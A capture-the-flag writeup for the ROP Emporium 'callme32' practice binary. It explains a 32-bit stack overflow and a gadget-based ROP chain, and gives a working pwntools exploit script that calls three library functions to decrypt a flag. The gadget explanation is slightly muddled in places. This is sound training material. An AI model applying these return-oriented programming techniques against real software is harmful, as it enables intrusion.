# ROP Emporium — `callme32` Writeup (x86)

## Overview

| Item | Detail |
|---|---|
| Binary | `callme32` — x86 (32-bit), not stripped, no PIE |
| Library | `libcallme32.so` — decrypts and prints the flag |
| Files | `key1.dat`, `key2.dat`, `encrypted_flag.dat` |
| Goal | Stack overflow → ROP chain calling `callme_one/two/three()` with args `0xDEADBEEF, 0xCAFEBABE, 0xD00DF00D` |

No PIE + no canary + NX = classic 32-bit ROP challenge.

## The Bug

`pwnme()` reads up to `0x200` bytes into a 40-byte stack buffer with `read()`,
but only sets aside `0x28` (40) bytes — a straightforward overflow.

**Offset to return address: 44 bytes** (40-byte buffer + 4-byte saved EBP,
32-bit stack alignment).

## The Gadget

```
0x080487f9: pop esi ; pop edi ; pop ebp ; ret
```

On x86, the cdecl calling convention passes arguments on the **stack**, not
in registers — so unlike the 64-bit version, this gadget isn't used to load
`callme_*` arguments directly. Instead each call site pushes its own
arguments via a `pop; pop; pop; ret` stack cleanup, letting the chain call
`callme_one`, `callme_two`, `callme_three` back-to-back with 3 dummy pop
slots + 3 real arguments per call.

## Chain Layout

```
[ 44 bytes padding                ]
[ callme_one@plt                  ]
[ gadget (pop esi;pop edi;pop ebp;ret) ]
[ arg1 ][ arg2 ][ arg3 ]
[ callme_two@plt                  ]
[ gadget                          ]
[ arg1 ][ arg2 ][ arg3 ]
[ callme_three@plt                ]
[ 0 (dummy return) ]
[ arg1 ][ arg2 ][ arg3 ]
```

## Exploit

```python
from pwn import *

context.binary = elf = ELF('./callme32')

callme_one   = elf.plt['callme_one']
callme_two   = elf.plt['callme_two']
callme_three = elf.plt['callme_three']

gadget = 0x080487f9  # pop esi ; pop edi ; pop ebp ; ret
arg1, arg2, arg3 = 0xDEADBEEF, 0xCAFEBABE, 0xD00DF00D

payload  = b'A' * 44
payload += p32(callme_one)   + p32(gadget) + p32(arg1) + p32(arg2) + p32(arg3)
payload += p32(callme_two)   + p32(gadget) + p32(arg1) + p32(arg2) + p32(arg3)
payload += p32(callme_three) + p32(0)      + p32(arg1) + p32(arg2) + p32(arg3)

p = process()
p.clean()
p.sendline(payload)
p.interactive()
```

Or automated with `pwntools.ROP`:

```python
rop = ROP(elf)
rop.callme_one(0xdeadbeef, 0xcafebabe, 0xd00df00d)
rop.callme_two(0xdeadbeef, 0xcafebabe, 0xd00df00d)
rop.callme_three(0xdeadbeef, 0xcafebabe, 0xd00df00d)
payload = b'A' * 44 + rop.chain()
```

## What the calls actually do (in `libcallme32.so`)

1. `callme_one` — reads the first bytes of `encrypted_flag.dat` into a heap buffer.
2. `callme_two` — XORs part of that buffer with `key1.dat`.
3. `callme_three` — XORs the rest with `key2.dat` **and** the three call
   arguments, then `puts()`s the decrypted flag.

Call order and correct arguments both matter — get either wrong and the flag
won't decrypt.

## Result

Running the exploit prints `"callme_one/two/three() called correctly"` for
each stage, followed by the decrypted flag.